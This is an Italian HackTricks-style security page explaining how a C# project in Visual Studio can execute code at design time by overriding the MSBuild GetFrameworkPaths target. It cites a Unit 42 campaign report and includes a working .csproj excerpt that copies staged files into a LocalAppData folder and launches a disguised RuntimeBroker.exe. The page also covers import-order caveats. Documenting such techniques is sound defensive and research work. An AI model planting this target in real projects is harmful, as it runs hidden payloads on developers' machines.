# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Esecuzione di MSBuild in fase di progettazione di un progetto Visual Studio

{{#include ../banners/hacktricks-training.md}}

Aprire un progetto C# in Visual Studio non equivale a leggerlo passivamente. La build in fase di progettazione richiama target MSBuild nominati per inizializzare IntelliSense, i riferimenti e il debugging **prima** che lo sviluppatore selezioni Build o Run. `GetFrameworkPaths` è uno di questi target. Un progetto che lo ridefinisce può trasformare il caricamento del progetto in un'esecuzione di codice nel contesto dell'utente, senza bisogno di fare clic su un payload separato.<sup>[[1]](#references)[[2]](#references)</sup>

Il progetto descritto dichiarava file di risorse, poi usava `MakeDir`, `Copy` e `Exec` all'interno del target sostitutivo per predisporre e avviare un payload presente nella stessa directory. Questo estratto ridotto conserva il percorso di esecuzione mostrato nella Figura 6 della fonte; deve essere inserito all'interno di un `.csproj`, non in un file XML autonomo.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**L’ordine di importazione è importante:** MSBuild usa l’*ultima* definizione di una destinazione. Non è garantito che una destinazione scritta in un file di progetto sostituisca la destinazione Microsoft se un’importazione successiva la ridefinisce. I progetti in stile SDK che usano `<Project Sdk="...">` importano implicitamente le destinazioni SDK dopo il corpo del progetto, quindi ispeziona l’ordine di importazione valutato invece di presumere che questa sostituzione funzioni esattamente in ogni progetto. `MSBuild.exe -preprocess:expanded.xml project.csproj` espande le importazioni senza compilare il progetto e può aiutare a individuare la definizione effettiva della destinazione.<sup>[[3]](#references)[[4]](#references)</sup>

Questa è una superficie di esecuzione dei progetti di sviluppo, non un’installazione di estensioni VSIX e, di per sé, non costituisce un’escalation dei privilegi. Se l’eseguibile predisposto usa un file `.exe.config` adiacente o una DLL malevoli, continua con [il dirottamento di AppDomainManager e il caricamento laterale di DLL](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/).

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Unit 42 - La campagna Blinder Tunnel prende di mira le infrastrutture irachene](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Integrazione con Visual Studio (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - Destinazioni MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - Riferimento della riga di comando di MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
